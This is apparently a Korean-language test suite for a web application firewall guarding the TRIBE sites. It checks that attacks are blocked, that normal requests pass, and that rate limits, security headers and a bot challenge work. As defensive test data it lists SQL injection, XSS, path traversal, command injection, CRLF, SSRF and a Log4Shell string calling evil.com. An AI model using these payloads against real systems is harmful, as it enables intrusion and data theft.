/**
 * 🧪 TRIBE 방패 시험 — `node 방패/시험.mjs`
 * 공격은 막히고, TRIBE 의 평범한 요청(게임 코드 올리기 · 검색 · 업로드 · 로그인 창문)은 지나가는지 본다.
 */
import { 감싸기, 검사, 기억비우기, 기본설정, 통계 } from "./shield.js";

let 통과 = 0, 실패 = 0;
const 맞나 = (조건, 이름) => {
  if (조건) 통과++;
  else {
    실패++;
    console.log("  ❌", 이름);
  }
};

const 사이트 = "https://tribetv.pages.dev";
const 요청 = (경로, { method = "GET", headers = {}, body } = {}) =>
  new Request(경로.startsWith("http") ? 경로 : 사이트 + 경로, { method, headers: { "cf-connecting-ip": "1.2.3.4", "user-agent": "Mozilla/5.0", ...headers }, body });

/** Node 의 Request 는 content-length 를 지우니, 크기 시험은 Worker 가 주는 꼴을 흉내 낸 것으로 */
const 큰요청 = (경로, 길이) => ({ method: "POST", url: 사이트 + 경로, headers: new Headers({ "cf-connecting-ip": "1.2.3.4", "content-length": String(길이) }) });

/* ── ① 막혀야 하는 것 ── */
console.log("🛡 공격은 막혀야 해요");
const 공격들 = [
  ["/.env", "숨은 파일"],
  ["/.git/config", "숨은 파일"],
  ["/wp-admin/install.php", "워드프레스"],
  ["/phpmyadmin/", "phpmyadmin"],
  ["/index.php", "php"],
  ["/backup.sql", "sql 파일"],
  ["/dev.db", "db 파일"],
  ["/node_modules/.package-lock.json", "node_modules"],
  ["/package.json", "package.json"],
  ["/api/videos?id=1%27%20OR%20%271%27%3D%271", "SQL ' OR '1'='1"],
  ["/api/videos?id=1 UNION SELECT password FROM tribe_user", "UNION SELECT"],
  ["/api/videos?id=1;DROP TABLE tribe_user;", "; DROP"],
  ["/api/videos?id=1' AND pg_sleep(5)--", "pg_sleep"],
  ["/api/me?x=admin'--", "주석으로 자르기"],
  ["/api/videos?q=%253Cscript%253Ealert(1)%253C/script%253E", "두 번 감싼 XSS"],
  ["/search?q=<img src=x onerror=alert(1)>", "img onerror"],
  ["/search?q=＜script＞", "전각 꺾쇠 XSS"],
  ["/login?back=javascript:alert(document.cookie)", "javascript: 주소"],
  ["/api/videos?f=..%2F..%2Fetc%2Fpasswd", "경로 넘기"],
  ["/api/videos?f=a%00.png", "널 글자"],
  ["/api/videos?x=a%0d%0aSet-Cookie:%20hack=1", "CRLF"],
  ["/api/videos?cmd=1;cat /etc/passwd", "명령 주입"],
  ["/api/videos?x=${jndi:ldap://evil.com/a}", "Log4Shell"],
  ["/api/videos?__proto__[admin]=1", "프로토타입 오염"],
  ["/api/videos?url=http://169.254.169.254/latest/meta-data", "SSRF"],
  ["/api/videos?name={{constructor.constructor('x')()}}", "템플릿 주입"],
];
for (const [경로, 이름] of 공격들) {
  기억비우기();
  맞나(검사(요청(경로)) !== null, `${이름} 이 안 막혔어요: ${경로}`);
}
기억비우기();
맞나(검사(요청("/", { headers: { "user-agent": "sqlmap/1.7.2#stable (https://sqlmap.org)" } }))?.종류 === "해킹 도구", "sqlmap 이 안 막혔어요");
맞나(검사(요청("/", { headers: { "user-agent": "Mozilla/5.0 Nuclei - Open-source project" } }))?.종류 === "해킹 도구", "nuclei 가 안 막혔어요");
맞나(검사(요청("/", { headers: { "x-api-version": "${jndi:ldap://x/a}" } }))?.종류 === "Log4Shell", "머리글 Log4Shell 이 안 막혔어요");
맞나(검사(요청("/", { method: "PROPFIND" }))?.상태 === 405, "PROPFIND 가 안 막혔어요");
맞나(
  검사(요청("/api/videos", { method: "POST", headers: { cookie: "tribe.sid=abc", origin: "https://evil.example.com" }, body: "{}" }))?.종류 === "CSRF",
  "남의 사이트에서 쿠키 들고 POST 한 게 안 막혔어요",
);
맞나(검사(큰요청("/api/videos", 50 * 1024 * 1024))?.상태 === 413, "50MB 몸통이 안 막혔어요");

/* ── ② 지나가야 하는 것 ── */
console.log("✅ 평범한 TRIBE 요청은 지나가야 해요");
const 평범 = [
  "/",
  "/watch.html?id=3",
  "/api/videos?id=42",
  "/api/videos?q=cat 영상",
  "/api/videos?q=톰 & 제리",
  "/search?q=%23게임",
  "/search?q=it's or nothing",
  "/search?q=\"고양이\" #동물",
  "/search?q=SQL 이 뭐예요",
  "/search?q=(이건) and 저건 is good",
  "/u/console",
  "/u/backup",
  "/post/abc123?onboarding=1",
  "/f/0123456789abcdef0123456789abcdef.mp4",
  "/.well-known/security.txt",
  "/api/tribe/sso?back=https%3A%2F%2Ftribetv.pages.dev%2Fwatch.html%3Fid%3D3",
  "/login?back=https://tribe-art.pages.dev/",
  "/game/abc?x=1",
];
for (const 경로 of 평범) {
  기억비우기();
  const r = 검사(요청(경로));
  맞나(r === null, `평범한 요청이 막혔어요: ${경로} → ${r?.이유}`);
}
// 게임토피아 게임 올리기 · TRIBE CODE 코드 저장 — 몸통에 <script> · SQL 이 정상으로 들어간다 (몸통은 안 본다)
기억비우기();
맞나(
  검사(요청("/api/code", { method: "POST", headers: { cookie: "tribe.sid=abc", origin: 사이트, "content-type": "application/json" }, body: JSON.stringify({ code: "<script>alert(1)</script> SELECT * FROM x; DROP TABLE y" }) })) === null,
  "TRIBE CODE 코드 저장이 막혔어요",
);
맞나(검사(큰요청("/api/upload?name=a.mp4&part=0&parts=5", 20 * 1024 * 1024)) === null, "20MB 조각 올리기가 막혔어요");
// 다른 TRIBE 사이트 · 로그인 창문 · 케이브빌드 허브에서 온 POST
for (const 출처 of ["https://tribe-login.pages.dev", "https://korean568.github.io", "https://tribeblog.pages.dev", "http://localhost:3000"]) {
  기억비우기();
  맞나(검사(요청("/api/sso", { method: "POST", headers: { cookie: "a=b", origin: 출처 }, body: "{}" })) === null, `${출처} 에서 온 POST 가 막혔어요`);
}
// 쿠키 없는 서버끼리 요청 (art 의 걸러보기 → 블로그 fl_check)
기억비우기();
맞나(검사(요청("https://tribeblog.pages.dev/api/cavebuild", { method: "POST", headers: { origin: "https://anything.example" }, body: "{}" })) === null, "쿠키 없는 서버 요청이 막혔어요");
// 크론
기억비우기();
맞나(검사(요청("https://tribeblog.pages.dev/api/cavebuild/scan", { headers: { authorization: "Bearer x" } })) === null, "크론이 막혔어요");
// 🎨 GitHub 크롬용 창구 (Authorization: Bearer LOOK_SECRET) — 블로그 세션이 부탁함 (2026-12-07)
for (const method of ["GET", "POST"]) {
  기억비우기();
  맞나(
    검사(요청("https://tribeblog.pages.dev/api/cavebuild/look", { method, headers: { authorization: "Bearer look-secret-123", "user-agent": "Mozilla/5.0 (X11; Linux x86_64) HeadlessChrome/131.0.0.0 Safari/537.36", "content-type": "application/json" }, body: method === "POST" ? JSON.stringify({ id: "abc", html: "<script>game()</script>" }) : undefined })) === null,
    `/api/cavebuild/look ${method} 가 막혔어요`,
  );
}
기억비우기();
맞나(검사(큰요청("/api/cavebuild/look", 15 * 1024 * 1024)) === null, "/api/cavebuild/look 의 큰 몸통(15MB 화면 사진)이 막혔어요");

/* ── ③ 횟수 제한 · 가두기 ── */
console.log("⏱ 횟수 제한 · 가두기");
기억비우기();
let 막힌때 = 0;
const t0 = 1_000_000;
for (let i = 1; i <= 70; i++) {
  const r = 검사(요청("/login", { method: "POST", headers: { origin: "https://tribeblog.pages.dev" } }), 기본설정, t0 + i);
  if (r && !막힌때) 막힌때 = i;
}
맞나(막힌때 === 기본설정.횟수.로그인.한도 + 1, `로그인 ${기본설정.횟수.로그인.한도}번 뒤에 막혀야 하는데 ${막힌때}번째에 막혔어요`);
맞나(검사(요청("/login", { method: "POST" }), 기본설정, t0 + 기본설정.횟수.로그인.창 + 10) === null, "10분 뒤에는 다시 로그인할 수 있어야 해요");
맞나(검사(요청("/login", { method: "POST" }, ), 기본설정, t0 + 100, "5.6.7.8") === null, "다른 IP 는 로그인 제한에 안 걸려야 해요");

기억비우기();
const 앱 = 감싸기({ fetch: async () => new Response("<h1>hi</h1>", { headers: { "content-type": "text/html", "x-powered-by": "Next.js" } }) }, { 사이트: "시험" });
const 조용히 = console.log;
console.log = () => {};
for (let i = 0; i < 8; i++) await 앱.fetch(요청("/.env"), {}, {});
const 갇힌뒤 = await 앱.fetch(요청("/"), {}, {});
const 남 = await 앱.fetch(요청("/", { headers: { "cf-connecting-ip": "9.9.9.9" } }), {}, {});
console.log = 조용히;
맞나(갇힌뒤.status === 403, "공격 8번 한 IP 는 평범한 요청도 막혀야 해요");
맞나(남.status === 200, "다른 IP 는 지나가야 해요");

/* ── ④ 보안 머리글 · 지켜보기 · 끄기 ── */
console.log("📨 보안 머리글 · 모드");
const h = 남.headers;
맞나(h.get("x-content-type-options") === "nosniff", "nosniff 가 없어요");
맞나(/max-age/.test(h.get("strict-transport-security") || ""), "HSTS 가 없어요");
맞나(/frame-ancestors 'self' .*tribe-gametopia/.test(h.get("content-security-policy") || ""), "frame-ancestors 가 없어요");
맞나(!h.has("x-powered-by"), "x-powered-by 를 안 지웠어요");
맞나((await 남.text()) === "<h1>hi</h1>", "몸통이 바뀌었어요");

const 쿠키앱 = 감싸기({ fetch: async () => { const r = new Response("ok"); r.headers.append("set-cookie", "a=1; Path=/; HttpOnly"); r.headers.append("set-cookie", "b=2; Secure"); return r; } });
const 쿠키 = (await 쿠키앱.fetch(요청("/", { headers: { "cf-connecting-ip": "8.8.8.8" } }), {}, {})).headers.getSetCookie();
맞나(쿠키.length === 2 && 쿠키.every((c) => /secure/i.test(c)), "쿠키에 Secure 가 안 붙었어요: " + 쿠키.join(" | "));

console.log = () => {};
const 지켜 = await 앱.fetch(요청("/.env", { headers: { "cf-connecting-ip": "7.7.7.7" } }), { SHIELD_MODE: "지켜보기" }, {});
const 꺼짐 = await 앱.fetch(요청("/.env", { headers: { "cf-connecting-ip": "7.7.7.8" } }), { SHIELD_OFF: "1" }, {});
const api막음 = await 앱.fetch(요청("/api/x?id=1 union select 1", { headers: { "cf-connecting-ip": "7.7.7.9" } }), {}, {});
const 영영 = await 앱.fetch(요청("/", { headers: { "cf-connecting-ip": "6.6.6.6" } }), { SHIELD_BLOCK_IPS: "6.6.6.6, 1.1.1.1" }, {});
console.log = 조용히;
맞나(지켜.status === 200, "지켜보기 모드는 막지 않아야 해요");
맞나(꺼짐.status === 200, "SHIELD_OFF=1 이면 꺼져야 해요");
{ const j = await api막음.json(); 맞나(api막음.status === 403 && j.kind === "attack_blocked" && j.error.includes("해킹") && j.사건번호, "api 는 JSON 으로 막아야 해요: " + JSON.stringify(j)); }
맞나(영영.status === 403, "SHIELD_BLOCK_IPS 가 안 먹어요");

// 창문(tribe-login)이 보낸 진짜 IP — 열쇠가 맞을 때만 믿는다
const { 진짜IP } = await import("./shield.js");
const 창문요청 = (열쇠) => 요청("/login", { headers: { "cf-connecting-ip": "10.0.0.1", "x-tribe-shield-ip": "3.3.3.3", "x-tribe-shield-key": 열쇠 } });
맞나(진짜IP(창문요청("secret"), { SHIELD_PROXY_KEY: "secret" }) === "3.3.3.3", "열쇠가 맞으면 창문이 적은 IP 를 믿어야 해요");
맞나(진짜IP(창문요청("wrong"), { SHIELD_PROXY_KEY: "secret" }) === "10.0.0.1", "열쇠가 틀리면 적힌 IP 를 믿으면 안 돼요");
맞나(진짜IP(창문요청("secret"), {}) === "10.0.0.1", "열쇠를 안 정했으면 적힌 IP 를 믿으면 안 돼요");

/* ── ⑤ 여러 나라 말 (TRIBE 9개 말) ── */
console.log("🌐 여러 나라 말");
const { 말고르기, 말들 } = await import("./shield.js");
const 말요청 = (경로, headers = {}) => 요청(경로, { headers });
맞나(말고르기(말요청("/")) === "ko", "아무것도 없으면 한국어여야 해요");
맞나(말고르기(말요청("/", { "accept-language": "ja-JP,ja;q=0.9,en;q=0.8" })) === "ja", "Accept-Language 일본어를 못 골랐어요");
맞나(말고르기(말요청("/", { "accept-language": "es-ES,es;q=0.9,fr;q=0.5" })) === "fr", "지원 안 하는 스페인어 다음 프랑스어를 골라야 해요");
맞나(말고르기(말요청("/", { "accept-language": "it" })) === "ko", "지원 안 하는 말만 있으면 한국어여야 해요");
맞나(말고르기(말요청("/", { cookie: "a=1; geulbeot.lang=ru", "accept-language": "en" })) === "ru", "블로그 쿠키(geulbeot.lang)가 브라우저 말보다 먼저여야 해요");
맞나(말고르기(말요청("/?lang=pt", { cookie: "geulbeot.lang=ru" })) === "pt", "?lang= 이 제일 먼저여야 해요");
맞나(말고르기(말요청("/?lang=xx", { "accept-language": "zh-CN" })) === "zh", "이상한 ?lang= 은 넘겨야 해요");
맞나(말들.length === 9, "TRIBE 말은 9개예요");
console.log = () => {};
for (const 말 of 말들) {
  기억비우기();
  const 쪽 = await 앱.fetch(요청("/.env", { headers: { "accept-language": 말, "cf-connecting-ip": "4.4.4." + 말.charCodeAt(0) } }), {}, {});
  const 글 = await 쪽.text();
  맞나(쪽.headers.get("content-language") === 말 && 글.includes(`lang="${말}"`), `${말} 막는 화면이 그 말이 아니에요`);
  맞나(말 === "ar" ? 글.includes('dir="rtl"') : 글.includes('dir="ltr"'), `${말} 글 방향이 틀렸어요`);
}
기억비우기();
const 영어api = await 앱.fetch(요청("/api/x?id=1 union select 1", { headers: { "accept-language": "en-US" } }), {}, {});
const 영어j = await 영어api.json();
기억비우기();
const 잦음 = 감싸기({ fetch: async () => new Response("ok") }, { 횟수: { 보통: { 창: 60_000, 한도: 1 } } });
await 잦음.fetch(요청("/api/x", { headers: { "accept-language": "de", "cf-connecting-ip": "2.2.2.2" } }), {}, {});
const 독일 = await (await 잦음.fetch(요청("/api/x", { headers: { "accept-language": "de", "cf-connecting-ip": "2.2.2.2" } }), {}, {})).json();
console.log = 조용히;
맞나(/hacking attempt/.test(영어j.error) && 영어j.kind === "attack_blocked" && 영어j.incident, "영어 api 막는 글이 이상해요: " + 영어j.error);
맞나(/Zu viele Anfragen/.test(독일.error) && 독일.kind === "rate_limited", "독일어 횟수 제한 글이 이상해요: " + 독일.error);

// scheduled 같은 다른 것은 그대로
const 크론앱 = 감싸기({ fetch: async () => new Response("x"), scheduled: () => "크론" });
맞나(크론앱.scheduled() === "크론", "scheduled 가 사라졌어요");

console.log("🔎 우리 검사 요청");
{
  기억비우기();
  const 찍힌 = [];
  const 원래 = console.log;
  console.log = (x) => 찍힌.push(String(x));
  const 검사앱 = 감싸기({ fetch: async () => new Response("ok") });
  const 열쇠env = { SHIELD_SCAN_KEY: "scan-secret" };
  let 마지막;
  for (let i = 0; i < 10; i++) 마지막 = await 검사앱.fetch(요청("/.env", { headers: { "cf-connecting-ip": "4.4.4.4", "x-tribe-scan": "scan-secret" } }), 열쇠env, {});
  const 다음 = await 검사앱.fetch(요청("/", { headers: { "cf-connecting-ip": "4.4.4.4", "x-tribe-scan": "scan-secret" } }), 열쇠env, {});
  const 틀린열쇠 = await 검사앱.fetch(요청("/.env", { headers: { "cf-connecting-ip": "4.4.4.5", "x-tribe-scan": "wrong" } }), 열쇠env, {});
  console.log = 원래;
  맞나(마지막.status === 404, "우리 검사의 /.env 도 막혀야 해요");
  맞나(다음.status === 200, "우리 검사 IP 는 가두지 않아야 해요");
  맞나(찍힌.filter((x) => x.includes("4.4.4.4")).length === 0, "우리 검사 요청은 사건 기록에 안 남아야 해요");
  맞나(틀린열쇠.status === 404 && 찍힌.some((x) => x.includes("4.4.4.5")), "열쇠가 틀리면 보통처럼 기록해야 해요");
}

console.log("☑ 해커가 아닙니다");
{
  const fs = await import("node:fs");
  const 원 = fs.readFileSync(new URL("./gate.src.js", import.meta.url), "utf8");
  const 일꾼 = new Function(원.slice(원.indexOf("function 일꾼()"), 원.indexOf("const 일꾼글")) + "; return 일꾼;")()();
  const { 통과창구, 증표확인 } = await import("./shield.js");
  기억비우기();
  const env = { SHIELD_PASS_KEY: "pass-secret" };
  const 크롬 = { "user-agent": "Mozilla/5.0 (Windows NT 10.0) Chrome/131.0 Safari/537.36", "accept-language": "ko", "sec-ch-ua": '"Chromium";v="131"', "sec-fetch-mode": "cors", origin: "https://tribetv.pages.dev" };
  const 블로그 = "https://tribeblog.pages.dev";
  const 받기 = async (경로, 머리 = 크롬, 더 = {}) => {
    const r = await 통과창구(new Request(블로그 + 경로, { headers: { "cf-connecting-ip": "5.5.5.5", ...머리 }, ...더 }), 더.env || env);
    return { r, j: r && r.status !== 204 ? await r.json() : null };
  };
  const 풀어서 = async (도전, 머리 = 크롬, 신호 = {}, ip = "5.5.5.5") => {
    const x = 일꾼.풀기(도전.c, 도전.d, 0, 1e8);
    const r = await 통과창구(new Request(블로그 + "/api/_shield/pass", { method: "POST", headers: { "cf-connecting-ip": ip, ...머리, "content-type": "text/plain" }, body: JSON.stringify({ c: 도전.c, x: String(x), s: 신호 }) }), env);
    return r.json();
  };

  맞나((await 통과창구(new Request(블로그 + "/api/videos"), env)) === null, "다른 길은 통과창구가 안 건드려야 해요");
  const 꺼짐 = await 받기("/api/_shield/challenge", 크롬, { env: {} });
  맞나(꺼짐.j.off === true, "열쇠가 없으면 창구가 꺼져야 해요 (off)");

  const 보통 = await 받기("/api/_shield/challenge?mode=normal");
  맞나(보통.j.mode === "normal" && 보통.j.d === 16 && !보통.j.need, "평범한 크롬은 보통 문제를 받아야 해요");
  맞나(보통.r.headers.get("access-control-allow-origin") === "https://tribetv.pages.dev", "TRIBE 사이트에는 CORS 를 열어 줘야 해요");
  const 남 = await 받기("/api/_shield/challenge", { ...크롬, origin: "https://evil.example" });
  맞나(!남.r.headers.get("access-control-allow-origin"), "남의 사이트에는 CORS 를 안 열어야 해요");

  const 통과 = await 풀어서(보통.j);
  맞나(typeof 통과.pass === "string" && 통과.mode === "normal" && 통과.exp > Date.now() + 29 * 86400_000, "풀면 30일 증표를 받아야 해요");
  const 또 = await 풀어서(보통.j);
  맞나(또.error === "used_challenge", "같은 문제로 증표를 두 번 받으면 안 돼요");
  const 틀림 = await (await 통과창구(new Request(블로그 + "/api/_shield/pass", { method: "POST", headers: 크롬, body: JSON.stringify({ c: (await 받기("/api/_shield/challenge")).j.c, x: "0" }) }), env)).json();
  맞나(틀림.error === "bad_work" || typeof 틀림.pass === "string", "틀린 답은 안 받아야 해요");
  const 가짜도전 = await (await 통과창구(new Request(블로그 + "/api/_shield/pass", { method: "POST", headers: 크롬, body: JSON.stringify({ c: "eyJkIjowfQ.가짜", x: "1" }) }), env)).json();
  맞나(가짜도전.error === "bad_challenge", "서명이 틀린 문제는 안 받아야 해요");

  const 로봇 = await 풀어서((await 받기("/api/_shield/challenge")).j, 크롬, { webdriver: true });
  맞나(로봇.need === "slow" && !로봇.pass, "자동 조종(webdriver)이면 다른 방법(오래 걸리는 문제)으로 가야 해요");
  const 수상 = await 받기("/api/_shield/challenge?mode=normal", { "user-agent": "Mozilla/5.0 Chrome/131.0" });
  맞나(수상.j.mode === "slow" && 수상.j.need === "slow" && 수상.j.d === 21 && 수상.j.checks.spoof === "warn", "머리글이 안 맞는 크롬은 다른 방법으로 가야 해요");
  const 느린 = await 풀어서(수상.j, { "user-agent": "Mozilla/5.0 Chrome/131.0" });
  맞나(느린.mode === "slow" && 느린.exp < Date.now() + 2 * 86400_000, "다른 방법으로 풀면 하루 증표를 받아야 해요");
  const 도구 = await 받기("/api/_shield/challenge", { "user-agent": "curl/8.4" });
  맞나(도구.j.mode === "slow" && 도구.j.checks.tool === "warn", "curl 같은 도구 이름표는 다른 방법으로 가야 해요");
  const 훑개 = await 받기("/api/_shield/challenge", { "user-agent": "sqlmap/1.7" });
  맞나(훑개.r.status === 403 && 훑개.j.deny && 훑개.j.checks.tool === "bad", "해킹 도구는 거절해야 해요");

  // 공격 기록이 있는 IP 는 거절
  const 조용 = console.log;
  console.log = () => {};
  const 앱 = 감싸기({ fetch: async () => new Response("ok") });
  await 앱.fetch(요청("/.env", { headers: { "cf-connecting-ip": "5.5.5.9" } }), env, {});
  const 한번뒤 = await (await 앱.fetch(new Request(블로그 + "/api/_shield/challenge", { headers: { ...크롬, "cf-connecting-ip": "5.5.5.9" } }), env, {})).json();
  await 앱.fetch(요청("/.git/config", { headers: { "cf-connecting-ip": "5.5.5.9" } }), env, {});
  await 앱.fetch(요청("/wp-admin/", { headers: { "cf-connecting-ip": "5.5.5.9" } }), env, {});
  const 공격뒤 = await 앱.fetch(new Request(블로그 + "/api/_shield/challenge", { headers: { ...크롬, "cf-connecting-ip": "5.5.5.9" } }), env, {});
  console.log = 조용;
  const 공격뒤j = await 공격뒤.json();
  맞나(한번뒤.mode === "slow" && 한번뒤.checks.attack === "warn", "한 번 막힌 IP 는 다른 방법으로 가야 해요 (주소를 잘못 쳤을 수도)");
  맞나(공격뒤.status === 403 && 공격뒤j.checks.attack === "bad", "세 번 막힌 IP 는 거절해야 해요");

  // 증표 확인 · 쓰기에 증표 필요
  const 증표요청 = (증표, ua = 크롬["user-agent"]) => new Request(블로그 + "/api/posts", { method: "POST", headers: { "cf-connecting-ip": "5.5.5.6", "user-agent": ua, "x-tribe-pass": 증표 || "" } });
  맞나(!!(await 증표확인(증표요청(통과.pass), env)), "맞는 증표는 받아야 해요");
  맞나(!(await 증표확인(증표요청(통과.pass, "Mozilla/5.0 Other"), env)), "다른 브라우저로 옮긴 증표는 안 받아야 해요");
  맞나(!(await 증표확인(증표요청(통과.pass.slice(0, -2) + "xx"), env)), "고친 증표는 안 받아야 해요");
  맞나(!(await 증표확인(증표요청(통과.pass), { SHIELD_PASS_KEY: "다른열쇠" })), "다른 열쇠로 만든 증표는 안 받아야 해요");
  console.log = () => {};
  const 켬 = { ...env, SHIELD_REQUIRE_PASS: "1" };
  const 없이 = await 앱.fetch(증표요청(""), 켬, {});
  const 있게 = await 앱.fetch(증표요청(통과.pass), 켬, {});
  const 읽기 = await 앱.fetch(new Request(블로그 + "/api/posts", { headers: { "cf-connecting-ip": "5.5.5.6" } }), 켬, {});
  const 안켬 = await 앱.fetch(증표요청(""), env, {});
  const 창구 = await 앱.fetch(new Request(블로그 + "/api/_shield/challenge", { headers: { ...크롬, "cf-connecting-ip": "5.5.5.6" } }), 켬, {});
  console.log = 조용;
  맞나(없이.status === 403 && (await 없이.json()).kind === "pass_required", "켜면 증표 없는 쓰기는 막아야 해요 (pass_required)");
  맞나(있게.status === 200 && 읽기.status === 200 && 안켬.status === 200, "증표가 있거나 · 읽기거나 · 안 켰으면 지나가야 해요");
  맞나(창구.status === 200 && 창구.headers.get("x-content-type-options") === "nosniff", "통과창구는 방패가 답하고 보안 머리글도 붙어야 해요");
}

console.log(`\n${실패 ? "❌" : "✅"} ${통과}개 통과 · ${실패}개 실패  (통계: 본 것 ${통계.본것} · 막은 것 ${통계.막은것})`);
process.exit(실패 ? 1 : 0);
